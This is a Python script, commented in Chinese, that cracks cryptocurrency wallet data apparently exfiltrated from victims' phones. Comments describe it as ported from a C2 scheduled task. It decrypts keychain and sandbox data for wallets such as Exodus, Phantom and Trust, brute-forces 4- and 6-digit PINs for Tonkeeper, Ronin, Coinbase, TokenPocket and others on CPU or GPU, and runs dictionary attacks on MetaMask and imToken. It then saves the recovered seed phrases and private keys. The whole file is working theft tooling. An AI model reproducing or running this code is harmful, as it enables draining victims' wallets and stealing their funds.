# -*- coding: utf-8 -*-
"""
独立暴力破解器 — 零命令行参数
================================

用法：把回传数据（.txt 或 .json，内容为回传 JSON）放到本目录，然后运行：

    python main.py

脚本自动完成：
  1. 扫描同目录所有 .txt / .json / .bin（自动跳过 decrypted_* 等输出文件）
  2. 无密码直解：Exodus / Coin98 / Uniswap / Phantom / Trust / Bitpie /
     Solflare / Bitget / Coin98-Sandbox（含同目录 sandbox 文件自动合并）
  3. PIN 数字穷举（多进程）：
       4 位：tonkeeper、tonhub、mytonwallet
       6 位：ronin、coinbase
  4. 长密码钱包（metamask / imtoken / tronlink / token_pocket / okx）：
     读取同目录 passwords.txt（每行一个候选密码，可选文件）逐条尝试
  5. TokenPocket 6 位交易密码穷举（GPU 批量 PBKDF2 或 CPU 多进程）
  6. 可选 GPU 加速：安装 CuPy 后（pip install cupy-cuda12x），
     PBKDF2 系钱包（tonhub/mytonwallet/coinbase/ronin/token_pocket）自动走 GPU 批量派生

结果写入 decrypted_<原文件名>.json。
"""
import base64
import binascii
import hashlib
import json
import multiprocessing
import os
import re
import sys
import time
from concurrent.futures import ProcessPoolExecutor, as_completed
from pathlib import Path

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

import wallet_password as wp  # noqa: E402

# PIN 位数映射（与 C2 定时任务一致）
DIGIT = {
    "tonkeeper": 4,
    "tonhub": 4,
    "mytonwallet": 4,
    "ronin": 6,
    "coinbase": 6,
}
# 长密码钱包（无法穷举，只能靠字典）
LONG_WALLETS = ("metamask", "imtoken", "tronlink", "token_pocket", "okx")
# TokenPocket 6 位交易密码穷举开关（PBKDF2-SHA256 系，GPU 可加速；纯 CPU 约 1-2 小时）
TP_BRUTE = True
# 输出文件前缀，扫描输入时跳过
SKIP_PREFIXES = ("decrypted_", "crack_", "ingested_", "result_", "progress_")
DICT_NAMES = ("passwords.txt", "dict.txt", "passwords.dict")


# ---------------------------------------------------------------------------
# 输入扫描与解析
# ---------------------------------------------------------------------------

def find_input_files():
    """同目录下可作为回传数据输入的文件（不含本工具自身输出）。"""
    files = []
    for path in sorted(HERE.iterdir()):
        if not path.is_file():
            continue
        if not path.suffix.lower() in (".txt", ".json", ".bin"):
            continue
        if path.name.lower() in ("requirements.txt", "使用说明.txt", "passwords.txt", "dict.txt"):
            continue
        if any(path.name.lower().startswith(p) for p in SKIP_PREFIXES):
            continue
        if path.name.endswith(".py"):
            continue
        files.append(path)
    return files


def extract_json_objects(text):
    """宽容提取文本中所有 JSON 对象/数组（txt 可能带杂讯）。"""
    dec = json.JSONDecoder()
    idx, n, out = 0, len(text), []
    while idx < n:
        while idx < n and text[idx] not in "{[":
            idx += 1
        if idx >= n:
            break
        try:
            obj, end = dec.raw_decode(text, idx)
        except json.JSONDecodeError:
            idx += 1
            continue
        out.append(obj)
        idx = end
    return out


def find_payload_obj(obj, depth=0):
    """递归定位包含 keychain 的回传数据对象（兼容各种外层包装）。"""
    if depth > 8:
        return None
    if isinstance(obj, dict):
        if "keychain" in obj:
            return obj
        for key in ("data", "payload", "result", "body", "json", "content", "export"):
            sub = obj.get(key)
            hit = find_payload_obj(sub, depth + 1)
            if hit:
                return hit
        for val in obj.values():
            hit = find_payload_obj(val, depth + 1)
            if hit:
                return hit
    elif isinstance(obj, list):
        for val in obj:
            hit = find_payload_obj(val, depth + 1)
            if hit:
                return hit
    return None


def load_payload(path):
    """读取 txt/json 回传数据，返回 payload dict 或 None。"""
    try:
        text = Path(path).read_text(encoding="utf-8", errors="replace")
    except OSError as e:
        print(f"[!] 读取失败 {path.name}: {e}")
        return None
    for obj in extract_json_objects(text):
        data = find_payload_obj(obj)
        if data is not None:
            data = dict(data)
            if "keychain" not in data:
                data["keychain"] = {"tables": {}, "wallets": {}}
            return data
    return None


def load_dict_passwords():
    """读取同目录 passwords.txt / dict.txt，每行一个候选密码。"""
    passwords = []
    for name in DICT_NAMES:
        path = HERE / name
        if not path.is_file():
            continue
        for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
            pwd = line.strip()
            if pwd and not pwd.startswith("#") and pwd not in passwords:
                passwords.append(pwd)
    return passwords


# ---------------------------------------------------------------------------
# PIN 爆破：材料准备 + 单次尝试（自 C2 定时任务移植，去掉数据库依赖）
# ---------------------------------------------------------------------------

def prepare_digit(data, wallet):
    """每种 PIN 钱包只取一次材料，后续逐个 PIN 只做密码运算。"""
    if wallet == "tonkeeper":
        chunk = None
        for item in data["keychain"]["wallets"].get("tonkeeper", {}).get("items", []):
            if item.get("account") == "encrypted_chunk0":
                chunk = wp.kc_json(item)
                break
        if chunk:
            return ("tonkeeper", chunk)
    elif wallet == "tonhub":
        embedded = wp._sandbox_file_bytes(data, "tonhub")
        mmkv = next(iter(embedded.values())) if embedded else None
        if mmkv is None:
            _source, mmkv = wp._load_tonhub_mmkv()
        if mmkv:
            text = mmkv.decode("latin-1", errors="replace")
            salt_m = re.search(r"ton-storage-passcode-naclA@([0-9a-fA-F]{64})", text)
            enc_m = re.search(r"ton-storage-passcode-enc-key-[0-9a-fA-F]{64}a`([A-Za-z0-9+/=]+)", text)
            state_m = re.search(r'\{"version":2,"selected":0,"addresses":\[.*?\]\}', text)
            if salt_m and enc_m and state_m:
                return (
                    "tonhub",
                    salt_m.group(1),
                    base64.b64decode(enc_m.group(1)),
                    json.loads(state_m.group()),
                )
    elif wallet == "mytonwallet":
        items = wp.items_for_wallet(data, "mytonwallet")
        hw = cred = None
        secrets = []
        for item in items:
            acc = item.get("account") or ""
            if acc == "mtw_enclave_data":
                hw = wp.kc_raw(item)
            elif acc == "auth:passcode_credential":
                cred = wp.kc_json(item)
            elif acc.startswith("secret#"):
                text = wp.kc_utf8(item)
                if text:
                    secrets.append(text.replace("\\/", "/"))
        if hw and cred and secrets:
            try:
                salt = base64.b64decode(cred["salt"])
                wrapped = base64.b64decode(cred["wrappedMasterKey"].replace("\\/", "/"))
                kek_enc = wp._mtw_gcm_open(hw, wrapped).decode("utf-8")
                return ("mytonwallet", salt, kek_enc, hw, secrets)
            except Exception:
                return None
    elif wallet == "coinbase":
        items = wp.items_for_wallet(data, "coinbase_wallet")
        blob = None
        for item in items:
            if item.get("account") == "coinbase-wallet" and "Mnemonic" in (item.get("service") or ""):
                blob = wp.kc_raw(item)
                break
        salt = wp._coinbase_pin_salt(data)
        if blob and salt:
            return ("coinbase", blob, salt)
    elif wallet == "ronin":
        items = wp.items_for_wallet(data, "ronin_wallet")
        wallet_pw = None
        seeds = []
        for item in items:
            acc = item.get("account") or ""
            parsed = wp.kc_json(item)
            if not parsed:
                continue
            if acc == "wallet-password" and parsed.get("WALLET_PASSWORD"):
                wallet_pw = json.loads(parsed["WALLET_PASSWORD"])
            if acc == "wallet-account":
                for key, val in parsed.items():
                    if key.startswith("SEED_PHRASE|"):
                        seeds.append(json.loads(val))
        if wallet_pw and seeds:
            return ("ronin", wallet_pw, seeds)
    return None


def _phrases_entry(phrases):
    if not phrases:
        return False, {}
    return True, {"status": "success", "mnemonics": [{"mnemonic": p} for p in phrases]}


def check_prepared(prepared, pin):
    """给定 PIN 做一次完整尝试，成功返回 (True, entry)。"""
    kind = prepared[0]
    if kind == "tonkeeper":
        pt = wp._tonkeeper_open_chunk(prepared[1], pin)
        if not pt:
            return False, {}
        return _phrases_entry(wp._tonkeeper_phrases(pt))
    if kind == "tonhub":
        _kind, salt_hex, enc_key_blob, state = prepared
        try:
            app_key = wp._tonhub_open_box(wp._tonhub_passcode_key(pin, salt_hex), enc_key_blob)
        except Exception:
            return False, {}
        phrases = []
        for item in state.get("addresses") or []:
            secret = item.get("secretKeyEnc")
            if not secret:
                continue
            try:
                pt = wp._tonhub_open_box(app_key, base64.b64decode(secret))
            except Exception:
                continue
            phrase = " ".join(pt.decode("utf-8", errors="replace").split())
            if wp._looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        return _phrases_entry(phrases)
    if kind == "mytonwallet":
        from Crypto.Protocol.KDF import PBKDF2
        from Crypto.Hash import SHA256

        salt, kek_enc, hw, secrets = prepared[1], prepared[2], prepared[3], prepared[4]
        try:
            kek = PBKDF2(pin.encode("utf-8"), salt, 32, count=100000, hmac_hash_module=SHA256)
            master = wp._mtw_gcm_open(kek, base64.b64decode(kek_enc))
        except Exception:
            return False, {}
        phrases = []
        for secret in secrets:
            try:
                inner = wp._mtw_gcm_open(hw, base64.b64decode(secret)).decode("utf-8")
                phrase = " ".join(wp._mtw_gcm_open(master, base64.b64decode(inner)).decode("utf-8").split())
            except Exception:
                continue
            if wp._looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        return _phrases_entry(phrases)
    if kind == "coinbase":
        import hashlib
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import unpad

        blob, salt = prepared[1], prepared[2]
        key = hashlib.pbkdf2_hmac("sha256", pin.encode("utf-8"), salt, 50000, dklen=32)
        try:
            pt = unpad(AES.new(key, AES.MODE_CBC, blob[:16]).decrypt(blob[16:]), 16)
            obj = json.loads(pt.decode("utf-8"))
        except Exception:
            return False, {}
        phrases = [
            val for val in (obj.values() if isinstance(obj, dict) else [])
            if isinstance(val, str) and wp._looks_like_mnemonic(val) and val
        ]
        return _phrases_entry(phrases)
    if kind == "ronin":
        wallet_pw, seeds = prepared[1], prepared[2]
        try:
            inner = wp._ronin_cryptojs_decrypt(wallet_pw, pin)
        except Exception:
            return False, {}
        phrases = []
        for blob in seeds:
            try:
                plain = wp._ronin_cryptojs_decrypt(blob, inner)
            except Exception:
                continue
            try:
                seed = json.loads(plain).get("seed")
            except Exception:
                seed = plain
            if seed and wp._looks_like_mnemonic(seed) and seed not in phrases:
                phrases.append(seed)
        if not phrases:
            return False, {}
        return True, {"status": "success", "mnemonics": [{"mnemonic": p} for p in phrases]}
    return False, {}


# ---------------------------------------------------------------------------
# 长密码钱包：单密码尝试（自 crack_common.try_wallet 移植）
# ---------------------------------------------------------------------------

def try_wallet(data, wallet, password):
    results = {}
    passwords = [password]
    if wallet == "tonkeeper":
        wp.process_tonkeeper(data, results, [], passwords)
        key = "tonkeeper"
    elif wallet == "tonhub":
        wp.process_tonhub(data, results, passwords)
        key = "tonhub"
    elif wallet == "mytonwallet":
        wp.process_mytonwallet(data, results, [], passwords)
        key = "mytonwallet"
    elif wallet == "ronin":
        wp.process_ronin_wallet(data, results, [], passwords)
        key = "ronin_wallet"
    elif wallet == "coinbase":
        wp.process_coinbase_wallet(data, results, [], passwords)
        key = "coinbase_wallet"
    elif wallet == "metamask":
        wp.process_metamask(data, results, [], passwords)
        key = "metamask"
    elif wallet == "imtoken":
        wp.process_imtoken(data, results, [], passwords)
        key = "imtoken"
    elif wallet == "tronlink":
        wp.process_tronlink(data, results, passwords)
        key = "tronlink"
    elif wallet == "okx":
        wp.process_okx(data, results, [], passwords)
        key = "okx"
    elif wallet == "token_pocket":
        try:
            wp.process_global_wallet(data, results, [password])
        except Exception as e:
            return False, {"status": "failed", "reason": str(e)}
        entry = results.get("global_wallet") or {}
        return entry.get("status") == "success", entry
    else:
        return False, {"status": "failed", "reason": "unknown wallet"}
    entry = results.get(key) or {}
    return entry.get("status") == "success", entry


def try_token_pocket(data, password):
    """TokenPocket 特殊路径：重建 sandbox tar 再试。"""
    import io
    import tarfile
    import tempfile

    files = {}
    files.update(wp._sandbox_file_bytes(data, "token_pocket"))
    files.update(wp._sandbox_file_bytes(data, "global_wallet"))
    if not files:
        return False, {"status": "failed", "reason": "no sandbox"}
    fd, path = tempfile.mkstemp(suffix=".tar")
    os.close(fd)
    try:
        with tarfile.open(path, "w") as tf:
            for name, raw in files.items():
                member = name if name.startswith("/") else "app/" + name
                info = tarfile.TarInfo(member)
                info.size = len(raw)
                tf.addfile(info, io.BytesIO(raw))
        phrases, keys = wp._global_wallet_secrets(path, [password])
    finally:
        try:
            os.remove(path)
        except OSError:
            pass
    if phrases or keys:
        return True, {
            "status": "success",
            "mnemonics": [{"mnemonic": p} for p in phrases],
            "privateKeys": [{"privateKey": k} for k in keys],
        }
    return False, {"status": "failed"}


# ---------------------------------------------------------------------------
# TokenPocket 6 位交易密码穷举
# ---------------------------------------------------------------------------

def tp_material(data):
    """预解析 TokenPocket F4SeCyr key 文件，返回 PBKDF2/AES 材料或 None。"""
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import unpad

    files = {}
    files.update(wp._sandbox_file_bytes(data, "token_pocket"))
    files.update(wp._sandbox_file_bytes(data, "global_wallet"))
    for path, raw in files.items():
        if "F4SeCyr" not in str(path):
            continue
        try:
            outer = unpad(
                AES.new(wp.GLOBAL_WALLET_FILE_KEY, AES.MODE_CBC, wp.GLOBAL_WALLET_FILE_IV).decrypt(raw),
                16,
            )
            obj = json.loads(outer)
            return {
                "salt": base64.b64decode(obj["salt"]),
                "iv": base64.b64decode(obj["iv"]),
                "ct": base64.b64decode(obj["encryptedKey"]),
                "rounds": int(obj["rounds"]),
            }
        except Exception:
            return None
    return None


def _tp_verify(mat, key_bytes):
    """用 PBKDF2 派生密钥验证候选 PIN：AES 解密 + 双层快速过滤 + P-521 公钥重建。"""
    from Crypto.Cipher import AES

    raw = AES.new(key_bytes, AES.MODE_CBC, mat["iv"]).decrypt(mat["ct"])
    # 快速过滤 1：P-521 未压缩公钥首字节必须是 0x04（错误密钥通过率 1/256）
    if raw[0] != 0x04:
        return False
    # 快速过滤 2：PKCS7 填充合法性（通过率 1/256）→ 约 1/65536 候选才做 P-521
    pad = raw[-1]
    if not (1 <= pad <= 16) or raw[-pad:] != bytes([pad] * pad):
        return False
    body = raw[:-pad]
    if len(body) != 199:
        return False
    public, secret = body[:133], body[133:199]
    try:
        _key, rebuilt = wp._p521_priv(secret)
    except Exception:
        return False
    return rebuilt == public


def _tp_derive(pin, mat):
    """PBKDF2-HMAC-SHA256 派生候选密钥（CPU 路径用 hashlib）。"""
    return hashlib.pbkdf2_hmac(
        "sha256", pin.encode("utf-8"), mat["salt"], mat["rounds"], 32
    )


def tp_cpu_brute(mat, workers):
    """CPU 多进程穷举 TokenPocket 6 位密码。"""
    total = 10 ** 6
    stop_flag = multiprocessing.Value("b", 0)
    n_chunks = max(workers * 4, 1)
    chunk = max(total // n_chunks, 1)
    ranges = [(s, min(s + chunk, total)) for s in range(0, total, chunk)]
    t0 = time.time()
    with ProcessPoolExecutor(
        max_workers=workers,
        initializer=_init_worker,
        initargs=("token_pocket", mat, 6, stop_flag),
    ) as pool:
        futures = [pool.submit(_brute_chunk, r) for r in ranges]
        for fut in as_completed(futures):
            pin, _entry = fut.result()
            if pin is not None:
                pool.shutdown(cancel_futures=True)
                return pin
    return None


def tp_gpu_brute(mat):
    """GPU 批量 PBKDF2 派生 + CPU 验证穷举 TokenPocket 6 位密码。"""
    import gpu_pbkdf2 as gpb

    total = 10 ** 6
    batch = gpb.batch_size()
    t0 = time.time()
    for start in range(0, total, batch):
        end = min(start + batch, total)
        pins = [str(i).zfill(6) for i in range(start, end)]
        keys = gpb.derive("sha256", pins, mat["salt"], mat["rounds"])
        for idx, key in enumerate(keys):
            if _tp_verify(mat, bytes(key)):
                dt = time.time() - t0
                print(f"    [gpu:token_pocket] 命中 {pins[idx]}（{dt:.1f}s）", flush=True)
                return pins[idx]
        dt = time.time() - t0
        print(
            f"    [gpu:token_pocket] {pins[-1]} / {total}"
            f"（{dt:.1f}s，{end / max(dt, 0.001):.0f}/s）", flush=True
        )
    return None


def brute_token_pocket(data, workers, gpu_enabled, mat):
    """穷举 TokenPocket 6 位交易密码，命中返回 PIN，未命中返回 None。"""
    print(f"  token_pocket: 开始穷举 6 位交易密码（10^6 候选，PBKDF2-{mat['rounds']} 轮）")
    t0 = time.time()
    if gpu_enabled and gpu_available():
        pin = tp_gpu_brute(mat)
    else:
        pin = tp_cpu_brute(mat, workers)
    dt = time.time() - t0
    if pin is not None:
        print(f"  token_pocket: 破解成功 PIN={pin}（{dt:.1f}s）")
    else:
        print(f"  token_pocket: 穷举完 10^6 候选，未命中（{dt:.1f}s）")
    return pin


# ---------------------------------------------------------------------------
# PIN 爆破：CPU 多进程
# ---------------------------------------------------------------------------

_CTX = {}


def _init_worker(kind, prepared, width, stop_flag):
    global _CTX
    import wallet_password as _wp  # noqa: F401
    _CTX = {"wp": _wp, "kind": kind, "prepared": prepared, "width": width, "stop": stop_flag}


def _brute_chunk(args):
    start, end = args
    ctx = _CTX
    total = end - start
    for i in range(start, end):
        if ctx["stop"].value:
            return None, None
        pin = str(i).zfill(ctx["width"])
        if ctx["kind"] == "token_pocket":
            ok = _tp_verify(ctx["prepared"], _tp_derive(pin, ctx["prepared"]))
        else:
            ok, entry = check_prepared(ctx["prepared"], pin)
        if ok:
            ctx["stop"].value = True
            return pin, None if ctx["kind"] == "token_pocket" else entry
        if i > start and (i - start) % 5000 == 0:
            print(f"    [{ctx['kind']}] {pin}  ({i - start}/{total})", flush=True)
    return None, None


def cpu_brute(prepared, width, workers):
    """多进程穷举 PIN，返回 (pin, entry) 或 (None, None)。"""
    total = 10 ** width
    if workers > 1 and total > 4000:
        stop_flag = multiprocessing.Value("b", 0)
        n_chunks = max(workers * 4, 1)
        chunk = max(total // n_chunks, 1)
        ranges = [(s, min(s + chunk, total)) for s in range(0, total, chunk)]
        t0 = time.time()
        with ProcessPoolExecutor(
            max_workers=workers,
            initializer=_init_worker,
            initargs=(prepared[0], prepared, width, stop_flag),
        ) as pool:
            futures = [pool.submit(_brute_chunk, r) for r in ranges]
            for fut in as_completed(futures):
                pin, entry = fut.result()
                if pin is not None:
                    pool.shutdown(cancel_futures=True)
                    return pin, entry
        return None, None
    # 小空间直接单进程
    for i in range(total):
        pin = str(i).zfill(width)
        ok, entry = check_prepared(prepared, pin)
        if ok:
            return pin, entry
        if i > 0 and i % 5000 == 0:
            print(f"    [{prepared[0]}] {pin}  ({i}/{total})", flush=True)
    return None, None


# ---------------------------------------------------------------------------
# PIN 爆破：GPU 路径（PBKDF2 系，验证仍在 CPU）
# ---------------------------------------------------------------------------

def _gpu_check(kind, prepared, pin, key):
    """用 GPU 派生出的 key 做验证（等价于 check_prepared 的密码派生之后部分）。"""
    if kind == "tonhub":
        _kind, salt_hex, enc_key_blob, state = prepared
        try:
            app_key = wp._tonhub_open_box(key, enc_key_blob)
        except Exception:
            return None
        phrases = []
        for item in state.get("addresses") or []:
            secret = item.get("secretKeyEnc")
            if not secret:
                continue
            try:
                pt = wp._tonhub_open_box(app_key, base64.b64decode(secret))
            except Exception:
                continue
            phrase = " ".join(pt.decode("utf-8", errors="replace").split())
            if wp._looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        if phrases:
            return {"status": "success", "password": pin,
                    "mnemonics": [{"mnemonic": p} for p in phrases]}
        return None
    if kind == "mytonwallet":
        _kind, salt, kek_enc, hw, secrets = prepared
        try:
            master = wp._mtw_gcm_open(key, base64.b64decode(kek_enc))
        except Exception:
            return None
        phrases = []
        for secret in secrets:
            try:
                inner = wp._mtw_gcm_open(hw, base64.b64decode(secret)).decode("utf-8")
                phrase = " ".join(wp._mtw_gcm_open(master, base64.b64decode(inner)).decode("utf-8").split())
            except Exception:
                continue
            if wp._looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        if phrases:
            return {"status": "success", "password": pin,
                    "mnemonics": [{"mnemonic": p} for p in phrases]}
        return None
    if kind == "coinbase":
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import unpad

        _kind, blob, salt = prepared
        try:
            pt = unpad(AES.new(key, AES.MODE_CBC, blob[:16]).decrypt(blob[16:]), 16)
            obj = json.loads(pt.decode("utf-8"))
        except Exception:
            return None
        phrases = [
            val for val in (obj.values() if isinstance(obj, dict) else [])
            if isinstance(val, str) and wp._looks_like_mnemonic(val) and val
        ]
        if phrases:
            return {"status": "success", "password": pin,
                    "mnemonics": [{"mnemonic": p} for p in phrases]}
        return None
    if kind == "ronin":
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import unpad

        _kind, wallet_pw, seeds = prepared
        try:
            ct = base64.b64decode(wallet_pw["cipher"])
            iv = binascii.unhexlify(wallet_pw["iv"])
            inner_pw = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16).decode("utf-8")
        except Exception:
            return None
        phrases = []
        for blob in seeds:
            try:
                plain = wp._ronin_cryptojs_decrypt(blob, inner_pw)
            except Exception:
                continue
            try:
                seed = json.loads(plain).get("seed")
            except Exception:
                seed = plain
            if seed and wp._looks_like_mnemonic(seed) and seed not in phrases:
                phrases.append(seed)
        if phrases:
            return {"status": "success", "password": inner_pw,
                    "mnemonics": [{"mnemonic": p} for p in phrases]}
        return None
    return None


_GPU = None


def gpu_available():
    global _GPU
    if _GPU is None:
        try:
            import gpu_pbkdf2 as gpb  # noqa: F401
            _GPU = gpb if gpb.available() else False
        except Exception:
            _GPU = False
    return bool(_GPU)


def gpu_brute(prepared, width):
    """GPU 批量派生 + CPU 验证穷举 PIN。"""
    import gpu_pbkdf2 as gpb

    kind = prepared[0]
    if kind == "tonhub":
        algo, salt, iters = "sha512", prepared[1].encode("utf-8"), 100000
    elif kind == "mytonwallet":
        algo, salt, iters = "sha256", prepared[1], 100000
    elif kind == "coinbase":
        algo, salt, iters = "sha256", prepared[2], 50000
    elif kind == "ronin":
        algo, salt, iters = "sha512", prepared[1]["salt"].encode("utf-8"), 5000
    else:
        return None, None

    total = 10 ** width
    batch = gpb.batch_size()
    t0 = time.time()
    for start in range(0, total, batch):
        end = min(start + batch, total)
        pins = [str(i).zfill(width) for i in range(start, end)]
        keys = gpb.derive(algo, pins, salt, iters)
        for idx, key in enumerate(keys):
            entry = _gpu_check(kind, prepared, pins[idx], bytes(key))
            if entry is not None:
                dt = time.time() - t0
                print(f"    [gpu:{kind}] 命中 {pins[idx]}（{dt:.1f}s）", flush=True)
                return pins[idx], entry
        dt = time.time() - t0
        print(f"    [gpu:{kind}] {pins[-1]} / {total}（{dt:.1f}s，{end / max(dt, 0.001):.0f}/s）", flush=True)
    return None, None


def brute_pin(data, wallet, workers, gpu_enabled):
    """爆破单个 PIN 钱包：准备材料 → CPU 多进程 / GPU 穷举。"""
    width = DIGIT[wallet]
    prepared = prepare_digit(data, wallet)
    if not prepared:
        print(f"  {wallet}: 材料缺失，跳过（数据中无加密材料）")
        return None
    print(f"  {wallet}: 开始穷举 {width} 位 PIN（10^{width} 候选）")
    t0 = time.time()
    if gpu_enabled and prepared[0] != "tonkeeper" and gpu_available():
        pin, entry = gpu_brute(prepared, width)
    else:
        if gpu_enabled and prepared[0] == "tonkeeper":
            print(f"    [{wallet}] scrypt 内存硬算法，GPU 收益有限，走 CPU 多进程")
        pin, entry = cpu_brute(prepared, width, workers)
    dt = time.time() - t0
    if pin is not None:
        print(f"  {wallet}: 破解成功 PIN={pin}（{dt:.1f}s）")
        return {"password": pin, "entry": entry}
    print(f"  {wallet}: 穷举完 {10 ** width} 个候选，未命中（{dt:.1f}s）")
    return None


# ---------------------------------------------------------------------------
# 字典尝试（长密码钱包）
# ---------------------------------------------------------------------------

def try_dict(data, passwords):
    """用字典密码逐个尝试长密码钱包；6 位纯数字密码顺带试 ronin/coinbase。"""
    if not passwords:
        return {}
    wallets = list(LONG_WALLETS)
    # 材料预检：无 TronLink 沙箱文件就跳过（避免每条密码都空试一次）
    if not wp._tronlink_sandbox_maps(data):
        wallets = [w for w in wallets if w != "tronlink"]
    found = {}
    for pwd in passwords:
        if len(pwd) == 6 and pwd.isdigit():
            for w in ("ronin", "coinbase"):
                if w in found:
                    continue
                ok, entry = try_wallet(data, w, pwd)
                if ok:
                    print(f"  {w}: 字典命中 {pwd}")
                    found[w] = {"password": pwd, "entry": entry}
        for w in wallets:
            if w in found:
                continue
            if w == "token_pocket":
                ok, entry = try_token_pocket(data, pwd)
            else:
                ok, entry = try_wallet(data, w, pwd)
            if ok:
                print(f"  {w}: 字典命中 {pwd}")
                found[w] = {"password": pwd, "entry": entry}
    return found


# ---------------------------------------------------------------------------
# 主流程
# ---------------------------------------------------------------------------

def collect_all_export(direct, pin_found, dict_found, tp_found=None):
    """合并直解 / PIN / 字典 / TP 穷举结果成统一 export 结构。"""
    export = {}
    for wallet, entry in (direct or {}).items():
        if entry:
            export.setdefault(wallet, entry)
    for wallet, hit in pin_found.items():
        if hit and hit.get("entry"):
            export[wallet] = hit["entry"]
    for wallet, hit in dict_found.items():
        if hit and hit.get("entry"):
            export[wallet] = hit["entry"]
    for wallet, hit in (tp_found or {}).items():
        if hit and hit.get("entry"):
            export[wallet] = hit["entry"]
    return export


def process_file(path, workers, gpu_enabled, dict_passwords):
    path = Path(path)
    print("=" * 72)
    print(f"[*] 处理 {path.name}")
    data = load_payload(path)
    if data is None:
        print("[!] 未找到含 keychain 的回传 JSON，跳过")
        return

    data = wp.attach_bitget_sandbox(data, str(path))
    data = wp.attach_tronlink_sandbox(data, str(path))

    wallets = wp.discover_wallets(data)
    print(f"[*] 识别到钱包: {', '.join(wallets) if wallets else '（无）'}")
    print(f"[*] 可穷举 PIN 钱包: {', '.join(w for w in DIGIT if w in wallets) or '（无）'}")

    # 1) 无密码直解
    print("[*] 第一层：无密码直解")
    direct = wp.decrypt_payload(data, extra_passwords=list(dict_passwords))
    for wallet, entry in (direct or {}).items():
        kinds = []
        if entry.get("mnemonics"):
            kinds.append(f"{len(entry['mnemonics'])} 助记词")
        if entry.get("privateKeys"):
            kinds.append(f"{len(entry['privateKeys'])} 私钥")
        if entry.get("zprvs"):
            kinds.append(f"{len(entry['zprvs'])} zprv")
        print(f"    {wallet}: {'，'.join(kinds)}")
    if not direct:
        print("    （直解无产出）")

    # 2) PIN 穷举
    print("[*] 第二层：PIN 穷举")
    pin_found = {}
    for wallet in DIGIT:
        if wallet not in wallets:
            continue
        hit = brute_pin(data, wallet, workers, gpu_enabled)
        if hit:
            pin_found[wallet] = hit

    # 3) 字典尝试
    if dict_passwords:
        print(f"[*] 第三层：字典尝试（{len(dict_passwords)} 条密码）")
        dict_found = try_dict(data, dict_passwords)
    else:
        print("[*] 第三层：无字典文件（可选：同目录放 passwords.txt，每行一个密码）")
        dict_found = {}

    # 4) TokenPocket 6 位交易密码穷举（字典未解开时才跑）
    tp_found = {}
    if TP_BRUTE and "token_pocket" not in dict_found:
        tp_mat = tp_material(data)
        if tp_mat:
            print("[*] 第四层：TokenPocket 6 位交易密码穷举")
            pin = brute_token_pocket(data, workers, gpu_enabled, tp_mat)
            if pin is not None:
                try:
                    ok, entry = try_token_pocket(data, pin)
                except Exception as e:  # 缺 sqlcipher 等环境问题
                    ok, entry = False, {"status": "failed", "reason": str(e)}
                if ok:
                    tp_found["token_pocket"] = {"password": pin, "entry": entry}
                else:
                    reason = entry.get("reason") if isinstance(entry, dict) else ""
                    tp_found["token_pocket"] = {"password": pin, "entry": {
                        "status": "pin_found",
                        "mnemonics": [],
                        "note": reason or "PIN 已破解；助记词读取需要 sqlcipher（本机未安装）",
                    }}

    # 汇总输出
    export = collect_all_export(direct, pin_found, dict_found, tp_found)
    out_path = HERE / f"decrypted_{path.stem}.json"
    summary = {
        "source": path.name,
        "wallets": wallets,
        "direct": direct,
        "pin": {w: {"password": h["password"], "entry": h["entry"]} for w, h in pin_found.items()},
        "dict": {w: {"password": h["password"], "entry": h["entry"]} for w, h in dict_found.items()},
        "tp_brute": {w: {"password": h["password"], "entry": h["entry"]} for w, h in tp_found.items()},
        "export": export,
    }
    with open(out_path, "w", encoding="utf-8") as f:
        json.dump(summary, f, indent=2, ensure_ascii=False)
    print(f"[*] 结果已写入 {out_path.name}")

    total = 0
    for entry in export.values():
        total += len(entry.get("mnemonics") or []) + len(entry.get("privateKeys") or []) + len(entry.get("zprvs") or [])
    print(f"[*] 共解出 {total} 条机密（{len(export)} 个钱包有产出）")


def main():
    files = find_input_files()
    if not files:
        print("同目录未找到 .txt / .json 回传数据文件。")
        print("请把回传数据（txt 或 json 格式）放到本目录后重新运行：python main.py")
        return 1

    dict_passwords = load_dict_passwords()
    workers = min(multiprocessing.cpu_count(), 16)

    gpu_enabled = gpu_available()
    if gpu_enabled:
        print(f"[GPU] 检测到 CUDA GPU，PBKDF2 系钱包将走 GPU 批量派生")
    else:
        print("[CPU] 未检测到 CuPy/CUDA，使用 CPU 多进程穷举（可选加速：pip install cupy-cuda12x）")
    print(f"[*] 输入文件 {len(files)} 个，CPU 进程 {workers}，字典密码 {len(dict_passwords)} 条")
    print(f"[*] 目录: {HERE}")

    for path in files:
        try:
            process_file(path, workers, gpu_enabled, dict_passwords)
        except Exception as e:  # noqa: BLE001
            print(f"[!] 处理 {path.name} 出错: {e}")
            import traceback
            traceback.print_exc()

    print("=" * 72)
    print("全部完成。结果见 decrypted_*.json")
    return 0


if __name__ == "__main__":
    multiprocessing.freeze_support()
    sys.exit(main())
